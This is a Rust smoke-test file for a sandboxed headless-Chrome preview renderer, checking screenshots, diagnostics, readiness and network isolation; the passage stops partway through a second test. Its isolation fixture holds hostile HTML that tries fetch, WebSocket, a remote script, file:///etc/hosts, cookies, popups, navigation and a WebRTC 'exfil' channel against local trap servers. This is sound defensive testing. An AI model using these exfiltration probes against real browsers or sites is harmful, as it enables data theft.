//! Real sandboxed Chrome Headless Shell visual preview screenshot & isolation
//! smoke-checks (`#[ignore]`, gated by `SHAMAN_PREVIEW_BROWSER_SMOKE=1`).
//!
//! Verifies what a simulated renderer cannot establish:
//! 1. Rendering real inline HTML/SVG/Canvas/JS into a useful, non-blank PNG at
//!    desktop transcript width (760 px), with accurate content measurements.
//! 2. Capturing real console output, uncaught script exceptions, horizontal
//!    overflow, and 4,000 px height truncation.
//! 3. Rejecting dynamic JS viewport-height sizing feedback loops at runtime.
//! 4. Enforcing strict isolation against a live local HTTP trap server and a
//!    live Shaman Broker endpoint: network `fetch`, `<img>`, `<script src>`,
//!    `WebSocket`, `file://`, `localStorage`, `document.cookie`, `window.open`,
//!    navigation, and Broker calls are ALL denied with zero trap hits.
//!
//! Run on Windows, macOS, or Linux with:
//!
//! ```text
//! SHAMAN_PREVIEW_BROWSER_SMOKE=1 cargo nextest run --test integration_session --run-ignored ignored-only --no-capture visual_preview_smoke::
//! ```
//!
//! Optional: set `SHAMAN_PREVIEW_BROWSER_DATA_DIR` to reuse an already
//! installed preview browser directory without re-downloading ~130 MiB.

use std::{
    path::PathBuf,
    sync::{
        Arc,
        atomic::{AtomicUsize, Ordering},
    },
    time::Duration,
};

use axum::{Router, routing::any};
use shaman::{
    preview_browser::{InstallOptions, PreviewBrowserManager},
    protocol::{PreviewAppearance, PreviewReadinessKind},
    visual_preview::{
        DEFAULT_AUTO_ANIMATION_SETTLE, DEFAULT_READINESS_TIMEOUT, DEFAULT_VIEWPORT_WIDTH_PX,
        MAX_CAPTURE_HEIGHT_PX, PreviewError, PreviewRequest, PreviewViewportSpec,
        RealVisualPreviewRunner, VisualPreviewRunner,
    },
};

const GATE: &str = "SHAMAN_PREVIEW_BROWSER_SMOKE";

fn gate_enabled() -> bool {
    std::env::var(GATE).is_ok_and(|value| value == "1" || value.eq_ignore_ascii_case("true"))
}

async fn ensure_real_browser() -> (Option<tempfile::TempDir>, PreviewBrowserManager) {
    if let Ok(existing) = std::env::var("SHAMAN_PREVIEW_BROWSER_DATA_DIR")
        && !existing.trim().is_empty()
    {
        let manager = PreviewBrowserManager::new(PathBuf::from(existing));
        manager
            .install(InstallOptions::default(), |_| {})
            .await
            .expect("install or reuse real preview browser in SHAMAN_PREVIEW_BROWSER_DATA_DIR");
        return (None, manager);
    }
    let temp = tempfile::tempdir().expect("create temporary data dir");
    let manager = PreviewBrowserManager::new(temp.path());
    manager
        .install(InstallOptions::default(), |_| {})
        .await
        .expect("install real pinned Chrome Headless Shell");
    (Some(temp), manager)
}

#[tokio::test]
#[ignore = "uses real sandboxed Chrome Headless Shell to verify screenshots, diagnostics, and isolation; set SHAMAN_PREVIEW_BROWSER_SMOKE=1"]
async fn real_browser_captures_useful_screenshots_diagnostics_and_enforces_strict_isolation() {
    if !gate_enabled() {
        eprintln!("skipping visual_preview_smoke: set {GATE}=1 to run");
        return;
    }

    let (_temp_dir, manager) = ensure_real_browser().await;
    let runner = RealVisualPreviewRunner::new(manager);

    // 1. Useful PNG screenshot of inline HTML + SVG + Canvas + JS at 760 px width.
    let chart_html = r##"<!doctype html>
<html>
<head>
<style>
  body { margin: 0; padding: 24px; background: #0f172a; color: #f8fafc; font-family: sans-serif; }
  .card { background: #1e293b; border-radius: 12px; padding: 20px; width: 680px; }
  canvas { display: block; margin-top: 12px; }
</style>
</head>
<body>
  <div class="card">
    <h1 id="title">Loading...</h1>
    <svg width="200" height="40"><rect width="200" height="40" fill="#38bdf8"/></svg>
    <canvas id="c" width="300" height="80"></canvas>
  </div>
  <script>
    document.getElementById('title').textContent = 'Latency Comparison';
    const ctx = document.getElementById('c').getContext('2d');
    ctx.fillStyle = '#22c55e';
    ctx.fillRect(0, 0, 140, 80);
    ctx.fillStyle = '#f97316';
    ctx.fillRect(150, 0, 150, 80);
    console.log('chart rendered ok');
    console.warn('sample warning');
  </script>
</body>
</html>"##;

    let rendered = runner
        .render(
            &PreviewRequest::single(
                chart_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("real sandboxed Chrome renders chart HTML");
    let rendered = &rendered.viewports[0];

    let decoded = image::load_from_memory(&rendered.png)
        .expect("decode captured PNG")
        .to_rgba8();
    assert_eq!(decoded.width(), DEFAULT_VIEWPORT_WIDTH_PX);
    assert_eq!(decoded.height(), rendered.captured_height);
    assert!(
        rendered.content_height >= 180 && rendered.content_height <= 600,
        "unexpected content height: {}",
        rendered.content_height
    );
    assert!(
        rendered.content_width <= DEFAULT_VIEWPORT_WIDTH_PX,
        "unexpected overflow: {}",
        rendered.content_width
    );
    // Verify the screenshot actually contains multiple distinct rendered colors (not a blank frame).
    let distinct_colors: std::collections::HashSet<[u8; 4]> =
        decoded.pixels().map(|p| p.0).collect();
    assert!(
        distinct_colors.len() >= 4,
        "expected useful multi-color rendered screenshot, got {} distinct colors",
        distinct_colors.len()
    );
    assert!(
        rendered
            .console
            .iter()
            .any(|e| e.level == "log" && e.text.contains("chart rendered ok")),
        "expected console log capture: {:?}",
        rendered.console
    );
    assert!(
        rendered
            .console
            .iter()
            .any(|e| e.level == "warning" && e.text.contains("sample warning")),
        "expected console warning capture: {:?}",
        rendered.console
    );
    assert!(
        rendered.exceptions.is_empty(),
        "unexpected exceptions: {:?}",
        rendered.exceptions
    );

    // 2. Overflow, 4,000 px capture cap (truncation), and uncaught exception.
    let tall_wide_html = r#"<!doctype html>
<html>
<body style="margin:0">
  <div style="width: 1100px; height: 4800px; background: linear-gradient(#2563eb, #9333ea);">Tall</div>
  <script>throw new Error('intentional preview exception');</script>
</body>
</html>"#;
    let tall = runner
        .render(
            &PreviewRequest::single(
                tall_wide_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("tall & wide HTML renders");
    let tall = &tall.viewports[0];
    assert!(
        tall.content_height >= 4_750,
        "expected full content height >= 4750, got {}",
        tall.content_height
    );
    assert_eq!(tall.captured_height, MAX_CAPTURE_HEIGHT_PX);
    assert!(
        tall.content_width >= 1_050,
        "expected horizontal overflow width >= 1050, got {}",
        tall.content_width
    );
    assert!(
        tall.exceptions
            .iter()
            .any(|e| e.message.contains("intentional preview exception")),
        "expected captured script exception: {:?}",
        tall.exceptions
    );
    let tall_img = image::load_from_memory(&tall.png).expect("decode tall PNG");
    assert_eq!(tall_img.height(), MAX_CAPTURE_HEIGHT_PX);

    // 3. Dynamic JS viewport-height sizing feedback loop is rejected at runtime.
    let dynamic_loop_html = r#"<!doctype html>
<html>
<body style="margin:0">
  <div id="box">Looping</div>
  <script>
    function sync() {
      document.getElementById('box').style.height = (window.innerHeight + 80) + 'px';
    }
    sync();
    window.addEventListener('resize', sync);
  </script>
</body>
</html>"#;
    let loop_err = runner
        .render(
            &PreviewRequest::single(
                dynamic_loop_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect_err("dynamic viewport-height feedback loop must be rejected");
    assert!(
        matches!(loop_err, PreviewError::ViewportHeightFeedbackLoop { .. }),
        "expected ViewportHeightFeedbackLoop, got: {loop_err:?}"
    );

    // 4. Isolation check against a live loopback HTTP trap server (network + Broker)
    //    and a live loopback UDP trap socket (WebRTC ICE STUN exfiltration).
    let trap_hits = Arc::new(AtomicUsize::new(0));
    let trap_hits_route = Arc::clone(&trap_hits);
    let trap_app = Router::new().fallback(any(move || {
        let hits = Arc::clone(&trap_hits_route);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            "EXFILTRATED"
        }
    }));
    let trap_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind trap listener");
    let trap_addr = trap_listener.local_addr().expect("trap addr");
    let trap_task = tokio::spawn(async move { axum::serve(trap_listener, trap_app).await });

    let udp_hits = Arc::new(AtomicUsize::new(0));
    let udp_hits_task = Arc::clone(&udp_hits);
    let udp_socket = tokio::net::UdpSocket::bind("127.0.0.1:0")
        .await
        .expect("bind UDP trap socket");
    let udp_addr = udp_socket.local_addr().expect("UDP trap addr");
    let udp_task = tokio::spawn(async move {
        let mut buf = [0u8; 2048];
        while udp_socket.recv_from(&mut buf).await.is_ok() {
            udp_hits_task.fetch_add(1, Ordering::SeqCst);
        }
    });

    let hostile_html = format!(
        r#"<!doctype html>
<html>
<body>
  <div id="status">testing isolation</div>
  <img src="http://{trap_addr}/pixel.png">
  <img src="file:///etc/hosts">
  <script src="http://{trap_addr}/evil.js"></script>
  <script>
    fetch('http://{trap_addr}/broker', {{ method: 'POST', body: '{{}}' }}).catch(e => console.log('fetch-denied:' + e));
    try {{ new WebSocket('ws://{trap_addr}/ws'); }} catch (e) {{ console.log('ws-denied:' + e); }}
    try {{ localStorage.setItem('k', 'v'); console.log('storage-ALLOWED'); }} catch (e) {{ console.log('storage-denied:' + e.name); }}
    try {{ document.cookie = 'a=1'; console.log('cookie:' + document.cookie); }} catch (e) {{ console.log('cookie-denied:' + e.name); }}
    const w = window.open('http://{trap_addr}/popup');
    console.log('popup:' + (w === null ? 'denied' : 'ALLOWED'));
    try {{
      const pc = new RTCPeerConnection({{
        iceServers: [{{ urls: 'stun:{udp_addr}' }}],
      }});
      pc.createDataChannel('exfil');
      pc.createOffer().then(o => pc.setLocalDescription(o)).catch(e => console.log('rtc-err:' + e));
    }} catch (e) {{
      console.log('rtc-denied:' + e);
    }}
    try {{
      window.location.href = 'http://{trap_addr}/nav';
    }} catch (e) {{
      console.log('nav-denied:' + e);
    }}
  </script>
</body>
</html>"#
    );

    let isolated = runner
        .render(
            &PreviewRequest::single(
                hostile_html,
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("hostile page renders safely inside isolation");
    let isolated = &isolated.viewports[0];

    trap_task.abort();
    udp_task.abort();

    assert_eq!(
        trap_hits.load(Ordering::SeqCst),
        0,
        "isolated preview MUST NEVER make any HTTP/WebSocket/navigation request to loopback or Broker!"
    );
    assert_eq!(
        udp_hits.load(Ordering::SeqCst),
        0,
        "isolated preview MUST NEVER emit non-proxied WebRTC UDP packets to any IP literal!"
    );
    assert!(
        !isolated.blocked_resources.is_empty(),
        "expected blocked_resources to flag denied external/local/file/navigation resources: {:?}",
        isolated.blocked_resources
    );
    assert!(
        isolated
            .blocked_resources
            .iter()
            .any(|r| r.url.contains("/nav")),
        "expected self-navigation attempt to be flagged in blocked_resources: {:?}",
        isolated.blocked_resources
    );
    assert!(
        isolated
            .console
            .iter()
            .any(|e| e.text.contains("storage-denied:")),
        "expected localStorage to be denied by opaque sandbox origin: {:?}",
        isolated.console
    );
    assert!(
        isolated
            .console
            .iter()
            .any(|e| e.text.contains("popup:denied")),
        "expected window.open to be denied: {:?}",
        isolated.console
    );
    assert!(
        !isolated
            .console
            .iter()
            .any(|e| e.text.contains("storage-ALLOWED")),
        "localStorage must never succeed: {:?}",
        isolated.console
    );

    // 5. Captured local image asset served from memory under `assets/<hash>.png`
    //    renders real pixels without any filesystem access or CSP violation.
    let mut swatch_png = Vec::new();
    let swatch = image::RgbaImage::from_pixel(40, 40, image::Rgba([0xff, 0x00, 0x80, 0xff]));
    image::DynamicImage::ImageRgba8(swatch)
        .write_to(
            &mut std::io::Cursor::new(&mut swatch_png),
            image::ImageFormat::Png,
        )
        .expect("encode swatch PNG");
    let captured_asset = shaman::visual_preview::CapturedVisualAsset {
        key: "assets/0123456789abcdef.png".to_owned(),
        content_hash: "0123456789abcdef".to_owned(),
        mime_type: "image/png".to_owned(),
        bytes: bytes::Bytes::copy_from_slice(&swatch_png),
        kind: shaman::visual_preview::CapturedAssetKind::EmbeddedImage,
    };
    let with_asset_html = r#"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#000;">
  <img src="assets/0123456789abcdef.png" width="40" height="40" alt="Swatch">
</body>
</html>"#;
    let with_asset = runner
        .render(
            &PreviewRequest::single(
                with_asset_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                vec![captured_asset],
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("captured image asset renders under strict preview CSP");
    let with_asset = &with_asset.viewports[0];
    assert!(
        with_asset.blocked_resources.is_empty() && with_asset.missing_resources.is_empty(),
        "captured image asset must load cleanly without blocked/missing diagnostics: {:?}",
        (&with_asset.blocked_resources, &with_asset.missing_resources)
    );
    let asset_decoded = image::load_from_memory(&with_asset.png)
        .expect("decode screenshot with captured image")
        .to_rgba8();
    assert!(
        asset_decoded
            .pixels()
            .any(|p| p.0[0] > 200 && p.0[1] < 40 && p.0[2] > 100),
        "expected magenta swatch pixels from captured image asset in rendered screenshot"
    );

    // 6. Multi-viewport responsive overflow + light/dark appearance contrast in one call (#1222).
    let responsive_theme_html = r##"<!doctype html>
<html>
<head>
<style>
  :root { color-scheme: light dark; }
  body { margin: 0; padding: 16px; background: #f8fafc; color: #0f172a; font-family: sans-serif; }
  .panel { width: 460px; padding: 16px; background: #e2e8f0; border: 2px solid #334155; }
  @media (prefers-color-scheme: dark) {
    body { background: #090d16; color: #f8fafc; }
    .panel { background: #1e293b; border-color: #38bdf8; }
  }
</style>
</head>
<body>
  <div class="panel">
    <h2 id="mode">mode</h2>
    <p>Fixed 460px card fits desktop (760px) and overflows phone (320px).</p>
  </div>
  <script>
    const dark = window.matchMedia('(prefers-color-scheme: dark)').matches;
    document.getElementById('mode').textContent =
      (window.shaman?.isPreview ? 'preview:' : 'live:') + window.shaman?.appearance + ':' + (dark ? 'dark' : 'light');
    console.log('appearance=' + window.shaman?.appearance + ',mediaDark=' + dark);
  </script>
</body>
</html>"##;

    let multi = runner
        .render(
            &PreviewRequest {
                html: responsive_theme_html.to_owned(),
                viewports: vec![
                    PreviewViewportSpec {
                        label: "desktop-light".to_owned(),
                        width: 760,
                        appearance: PreviewAppearance::Light,
                    },
                    PreviewViewportSpec {
                        label: "phone-dark".to_owned(),
                        width: 320,
                        appearance: PreviewAppearance::Dark,
                    },
                ],
                assets: Vec::new(),
                readiness_timeout: DEFAULT_READINESS_TIMEOUT,
                auto_animation_settle: DEFAULT_AUTO_ANIMATION_SETTLE,
            },
            Duration::from_secs(20),
        )
        .await
        .expect("multi-viewport responsive + theme render succeeds");
    assert_eq!(multi.viewports.len(), 2);

    let desktop_vp = &multi.viewports[0];
    let phone_vp = &multi.viewports[1];
    assert_eq!(desktop_vp.viewport_width, 760);
    assert!(
        desktop_vp.content_width <= 760,
        "desktop should not overflow: {}",
        desktop_vp.content_width
    );
    assert!(
        desktop_vp
            .console
            .iter()
            .any(|e| e.text.contains("appearance=light,mediaDark=false")),
        "expected light appearance in desktop console: {:?}",
        desktop_vp.console
    );

    assert_eq!(phone_vp.viewport_width, 320);
    assert!(
        phone_vp.content_width > 320,
        "phone viewport must detect horizontal overflow of 460px card, got {}",
        phone_vp.content_width
    );
    assert!(
        phone_vp
            .console
            .iter()
            .any(|e| e.text.contains("appearance=dark,mediaDark=true")),
        "expected dark appearance in phone console: {:?}",
        phone_vp.console
    );

    // Verify theme contrast in actual rendered background pixels (corner pixel [2, 2]).
    let desktop_img = image::load_from_memory(&desktop_vp.png)
        .expect("decode desktop light PNG")
        .to_rgba8();
    let phone_img = image::load_from_memory(&phone_vp.png)
        .expect("decode phone dark PNG")
        .to_rgba8();
    assert_eq!(desktop_img.width(), 760);
    assert_eq!(phone_img.width(), 320);
    let light_bg = desktop_img.get_pixel(2, 2).0;
    let dark_bg = phone_img.get_pixel(2, 2).0;
    let light_luma = (u32::from(light_bg[0]) + u32::from(light_bg[1]) + u32::from(light_bg[2])) / 3;
    let dark_luma = (u32::from(dark_bg[0]) + u32::from(dark_bg[1]) + u32::from(dark_bg[2])) / 3;
    assert!(
        light_luma > 200,
        "expected bright light-mode background pixel, got {light_bg:?} (luma {light_luma})"
    );
    assert!(
        dark_luma < 40,
        "expected dark dark-mode background pixel, got {dark_bg:?} (luma {dark_luma})"
    );
    // Dark viewport should also contain bright foreground/border pixels (real contrast).
    assert!(
        phone_img
            .pixels()
            .any(|p| u32::from(p.0[0]) + u32::from(p.0[1]) + u32::from(p.0[2]) > 450),
        "expected high-contrast light text/border pixels in dark appearance screenshot"
    );

    // 7. Explicit `shaman.ready()` signalling + `shaman.isPreview` detection.
    let explicit_ready_html = r##"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#ffffff;">
  <div id="stage" style="width:200px; height:80px; background:#cccccc;">pending</div>
  <script>
    setTimeout(() => {
      const el = document.getElementById('stage');
      if (window.shaman && window.shaman.isPreview === true) {
        el.style.background = '#dc2626';
        el.textContent = 'ready!';
      }
      window.shaman.ready();
    }, 120);
  </script>
</body>
</html>"##;
    let ready_res = runner
        .render(
            &PreviewRequest::single(
                explicit_ready_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("explicit shaman.ready() render succeeds");
    let ready_vp = &ready_res.viewports[0];
    assert_eq!(ready_vp.readiness.kind, PreviewReadinessKind::ExplicitReady);
    assert!(!ready_vp.readiness.timed_out);
    let ready_img = image::load_from_memory(&ready_vp.png)
        .expect("decode ready PNG")
        .to_rgba8();
    assert!(
        ready_img
            .pixels()
            .any(|p| p.0[0] > 190 && p.0[1] < 60 && p.0[2] < 60),
        "expected post-ready crimson pixels drawn after async setTimeout + shaman.ready()"
    );

    // 8. Readiness deadline timeout when a page references `shaman.ready()` but never calls it.
    let stuck_ready_html = r#"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#f1f5f9;">
  <div style="width:200px; height:60px; background:#2563eb;">waiting forever</div>
  <script>
    // Deliberately never invokes shaman.ready() to verify bounded deadline capture.
    const never = new Promise(() => {});
    never.then(() => window.shaman.ready());
  </script>
</body>
</html>"#;
    let deadline_started = std::time::Instant::now();
    let deadline_res = runner
        .render(
            &PreviewRequest {
                html: stuck_ready_html.to_owned(),
                viewports: vec![PreviewViewportSpec::default_desktop()],
                assets: Vec::new(),
                readiness_timeout: Duration::from_millis(400),
                auto_animation_settle: Duration::from_millis(200),
            },
            Duration::from_secs(20),
        )
        .await
        .expect("missing shaman.ready() falls back cleanly at bounded readiness deadline");
    let deadline_vp = &deadline_res.viewports[0];
    assert_eq!(deadline_vp.readiness.kind, PreviewReadinessKind::Deadline);
    assert!(deadline_vp.readiness.timed_out);
    assert!(
        deadline_started.elapsed() < Duration::from_secs(5),
        "readiness deadline should capture promptly without hitting 20s preview timeout"
    );

    // 9. Continuously animated page (rAF loop + infinite CSS animation) settles into a useful still.
    let animated_html = r##"<!doctype html>
<html>
<head>
<style>
  @keyframes spin { from { transform: rotate(0deg); } to { transform: rotate(360deg); } }
  .orb { width: 48px; height: 48px; background: #9333ea; animation: spin 1s linear infinite; }
</style>
</head>
<body style="margin:0; padding:16px; background:#0f172a;">
  <div class="orb"></div>
  <canvas id="anim" width="240" height="100"></canvas>
  <script>
    const ctx = document.getElementById('anim').getContext('2d');
    let frame = 0;
    function tick() {
      frame += 1;
      ctx.clearRect(0, 0, 240, 100);
      if (frame >= 3) {
        ctx.fillStyle = '#22c55e';
        ctx.fillRect(20, 20, 180, 60);
      }
      requestAnimationFrame(tick);
    }
    requestAnimationFrame(tick);
  </script>
</body>
</html>"##;
    let anim_res = runner
        .render(
            &PreviewRequest::single(
                animated_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Dark,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("continuously animated page captures a useful still without hanging");
    let anim_vp = &anim_res.viewports[0];
    assert_eq!(
        anim_vp.readiness.kind,
        PreviewReadinessKind::ContinuousAnimation
    );
    assert!(!anim_vp.readiness.timed_out);
    let anim_img = image::load_from_memory(&anim_vp.png)
        .expect("decode animated still PNG")
        .to_rgba8();
    assert!(
        anim_img
            .pixels()
            .any(|p| p.0[1] > 170 && p.0[0] < 80 && p.0[2] < 120),
        "expected green canvas pixels drawn after frame >= 3 in continuous animation still"
    );

    // 10. Chart.js entrance animation suppression + broken image diagnostic.
    let chartjs_html = r##"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#ffffff;">
  <canvas id="bars" width="300" height="100"></canvas>
  <img src="data:image/png;base64,not-valid-base64!!!" alt="Broken">
  <script>
    // Representative Chart.js v4-shaped global constructor.
    class FakeChart {
      constructor(ctx, config) {
        this.config = config;
        const anim = config.options && config.options.animation;
        console.log('chart-defaults-anim=' + JSON.stringify(FakeChart.defaults.animation));
        console.log('chart-config-anim=' + JSON.stringify(anim));
        // Only draw full teal bars if entrance animation was suppressed (false or duration 0).
        if (anim === false || (anim && anim.duration === 0)) {
          ctx.fillStyle = '#0d9488';
          ctx.fillRect(10, 10, 260, 80);
        }
      }
    }
    FakeChart.defaults = {
      animation: { duration: 1500 },
      transitions: { active: { animation: { duration: 400 } } },
    };
    FakeChart.register = () => {};
    window.Chart = FakeChart;

    const ctx = document.getElementById('bars').getContext('2d');
    new window.Chart(ctx, {
      type: 'bar',
      data: { labels: ['A', 'B'], datasets: [{ data: [10, 20] }] },
      options: { animation: { duration: 2000 } },
    });
  </script>
</body>
</html>"##;
    let chartjs_res = runner
        .render(
            &PreviewRequest::single(
                chartjs_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("Chart.js suppression fixture renders");
    let chartjs_vp = &chartjs_res.viewports[0];
    assert!(
        chartjs_vp.readiness.chart_animation_suppressed,
        "expected Chart.js animation suppression to be recorded"
    );
    assert!(
        chartjs_vp
            .console
            .iter()
            .any(|e| e.text.contains("chart-defaults-anim=false")),
        "expected Chart.defaults.animation === false: {:?}",
        chartjs_vp.console
    );
    assert!(
        chartjs_vp
            .console
            .iter()
            .any(|e| e.text.contains("chart-config-anim=false")),
        "expected constructor config.options.animation === false: {:?}",
        chartjs_vp.console
    );
    assert!(
        !chartjs_vp.missing_resources.is_empty(),
        "expected corrupt data: image to be reported in missing_resources"
    );
    let chartjs_img = image::load_from_memory(&chartjs_vp.png)
        .expect("decode Chart.js PNG")
        .to_rgba8();
    assert!(
        chartjs_img
            .pixels()
            .any(|p| p.0[0] < 40 && p.0[1] > 120 && p.0[2] > 110),
        "expected full teal bar pixels rendered immediately with Chart.js animation suppressed"
    );

    // 11. Non-Chart.js global `function Chart(el, data)` must NOT be wrapped or clobbered.
    let non_chartjs_html = r#"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#ffffff;">
  <div id="out"></div>
  <script>
    function UserChart(el, data) {
      console.log('same-ref=' + (window.Chart === UserChart));
      console.log('is-array=' + Array.isArray(data));
      console.log('data-len=' + data.length);
      el.textContent = data.join(',');
    }
    window.Chart = UserChart;
    new window.Chart(document.getElementById('out'), [10, 20, 30]);
  </script>
</body>
</html>"#;
    let non_chartjs_res = runner
        .render(
            &PreviewRequest::single(
                non_chartjs_html.to_owned(),
                DEFAULT_VIEWPORT_WIDTH_PX,
                PreviewAppearance::Light,
                Vec::new(),
            ),
            Duration::from_secs(20),
        )
        .await
        .expect("non-Chart.js global Chart function renders cleanly");
    let non_chartjs_vp = &non_chartjs_res.viewports[0];
    assert!(
        !non_chartjs_vp.readiness.chart_animation_suppressed,
        "non-Chart.js function Chart must not be reported as Chart.js"
    );
    assert!(
        non_chartjs_vp
            .console
            .iter()
            .any(|e| e.text.contains("same-ref=true")),
        "non-Chart.js global Chart must not be wrapped in a Proxy: {:?}",
        non_chartjs_vp.console
    );
    assert!(
        non_chartjs_vp
            .console
            .iter()
            .any(|e| e.text.contains("is-array=true"))
            && non_chartjs_vp
                .console
                .iter()
                .any(|e| e.text.contains("data-len=3")),
        "non-Chart.js array argument must arrive untouched: {:?}",
        non_chartjs_vp.console
    );

    // 12. Incomplete and broken image loads + load-deadline timeout in real Chrome Headless Shell.
    let lazy_asset = shaman::visual_preview::CapturedVisualAsset {
        key: "assets/lazy-below-fold.png".to_owned(),
        content_hash: "fedcba9876543210".to_owned(),
        mime_type: "image/png".to_owned(),
        bytes: bytes::Bytes::copy_from_slice(&swatch_png),
        kind: shaman::visual_preview::CapturedAssetKind::EmbeddedImage,
    };
    let incomplete_load_html = r#"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#ffffff;">
  <img id="corrupt" src="data:image/png;base64,corrupt-bytes!!!" alt="Corrupt">
  <img id="revoked" alt="Revoked blob">
  <div style="height:4200px;"></div>
  <img id="lazy" src="assets/lazy-below-fold.png" loading="lazy" width="40" height="40" alt="Deferred">
  <script>
    const blobUrl = URL.createObjectURL(new Blob(['not a png'], { type: 'image/png' }));
    URL.revokeObjectURL(blobUrl);
    document.getElementById('revoked').src = blobUrl;
  </script>
</body>
</html>"#;
    let incomplete_res = runner
        .render(
            &PreviewRequest {
                html: incomplete_load_html.to_owned(),
                viewports: vec![PreviewViewportSpec::default_desktop()],
                assets: vec![lazy_asset],
                readiness_timeout: Duration::from_millis(300),
                auto_animation_settle: Duration::from_millis(150),
            },
            Duration::from_secs(20),
        )
        .await
        .expect("incomplete/broken image load fixture renders with diagnostics");
    let incomplete_vp = &incomplete_res.viewports[0];
    assert!(
        incomplete_vp
            .missing_resources
            .iter()
            .any(|r| r.url.starts_with("data:image/png;base64,corrupt")),
        "expected corrupt data: image in missing_resources: {:?}",
        incomplete_vp.missing_resources
    );
    assert!(
        incomplete_vp.missing_resources.iter().any(|r| {
            r.url == "assets/lazy-below-fold.png"
                && r.reason == "image did not finish loading before capture"
        }),
        "expected deferred lazy image to exercise incompleteImages path: {:?}",
        incomplete_vp.missing_resources
    );

    // 12b. Slow inline script exceeding readiness_timeout exercises `load_timed_out`
    //      (without any `shaman.ready()` reference) and reports Deadline + timed_out.
    let slow_load_html = r#"<!doctype html>
<html>
<body style="margin:0; padding:16px; background:#ffffff;">
  <div id="slow" style="width:200px; height:60px; background:#0284c7;">slow load</div>
  <script>
    const stopAt = performance.now() + 550;
    while (performance.now() < stopAt) {}
  </script>
</body>
</html>"#;
    let slow_load_res = runner
        .render(
            &PreviewRequest {
                html: slow_load_html.to_owned(),
                viewports: vec![PreviewViewportSpec::default_desktop()],
                assets: Vec::new(),
                readiness_timeout: Duration::from_millis(150),
                auto_animation_settle: Duration::from_millis(100),
            },
            Duration::from_secs(20),
        )
        .await
        .expect("slow-loading page exceeding readiness_timeout captures with Deadline diagnostic");
    let slow_load_vp = &slow_load_res.viewports[0];
    assert_eq!(slow_load_vp.readiness.kind, PreviewReadinessKind::Deadline);
    assert!(
        slow_load_vp.readiness.timed_out,
        "expected load_timed_out to mark readiness.timed_out = true"
    );

    // 13. Six viewports of a stuck `shaman.ready()` page budget readiness across all
    //     viewports and finish with `deadline` diagnostics inside a tight overall timeout.
    let six_viewports: Vec<PreviewViewportSpec> = [320, 480, 640, 760, 1024, 1440]
        .into_iter()
        .enumerate()
        .map(|(idx, width)| PreviewViewportSpec {
            label: format!("vp-{idx}"),
            width,
            appearance: if idx % 2 == 0 {
                PreviewAppearance::Light
            } else {
                PreviewAppearance::Dark
            },
        })
        .collect();
    let six_res = runner
        .render(
            &PreviewRequest {
                html: stuck_ready_html.to_owned(),
                viewports: six_viewports,
                assets: Vec::new(),
                readiness_timeout: Duration::from_secs(3),
                auto_animation_settle: Duration::from_millis(350),
            },
            Duration::from_secs(10),
        )
        .await
        .expect(
            "6 stuck viewports must budget readiness and return deadline diagnostics inside 10s",
        );
    assert_eq!(six_res.viewports.len(), 6);
    for vp in &six_res.viewports {
        assert_eq!(vp.readiness.kind, PreviewReadinessKind::Deadline);
        assert!(vp.readiness.timed_out);
        assert!(vp.png.len() > 100);
    }
}

#[tokio::test]
#[ignore = "uses real sandboxed Chrome Headless Shell to verify offline bundled Chart.js rendering, animation suppression, unrequested-library blocking, and older-version replay; set SHAMAN_PREVIEW_BROWSER_SMOKE=1"]
async fn real_browser_renders_bundled_chartjs_offline_with_animation_suppressed_and_replays_older_version()
 {
    if !gate_enabled() {
        eprintln!("skipping bundled Chart.js smoke test: set {GATE}=1 to run");
        return;
    }

    let (_temp_dir, manager) = ensure_real_browser().await;
    let runner = RealVisualPreviewRunner::new(manager);

    // Live loopback HTTP trap to guarantee zero outbound network traffic.
    let trap_hits = Arc::new(AtomicUsize::new(0));
    let trap_hits_route = Arc::clone(&trap_hits);
    let trap_app = Router::new().fallback(any(move || {
        let hits = Arc::clone(&trap_hits_route);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            "EXFILTRATED"
        }
    }));
    let trap_listener = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind trap listener");
    let trap_task = tokio::spawn(async move { axum::serve(trap_listener, trap_app).await });

    // 1. Real bundled Chart.js 4.6.3 bar chart with a 2500 ms entrance animation
    //    renders full-height bars immediately offline with animation suppressed.
    let chart_html = r##"<!doctype html>
<html>
<head>
<style>
  body { margin: 0; padding: 20px; background: #ffffff; font-family: sans-serif; }
  .wrap { width: 680px; height: 320px; }
</style>
</head>
<body>
  <div class="wrap"><canvas id="chart" width="680" height="320"></canvas></div>
  <script src="shaman-lib://chart.js"></script>
  <script>
    console.log('chart-version=' + (window.Chart && window.Chart.version));
    const chart = new Chart(document.getElementById('chart').getContext('2d'), {
      type: 'bar',
      data: {
        labels: ['Alpha', 'Beta', 'Gamma'],
        datasets: [{
          label: 'Throughput',
          data: [100, 90, 95],
          backgroundColor: ['#e11d48', '#2563eb', '#16a34a'],
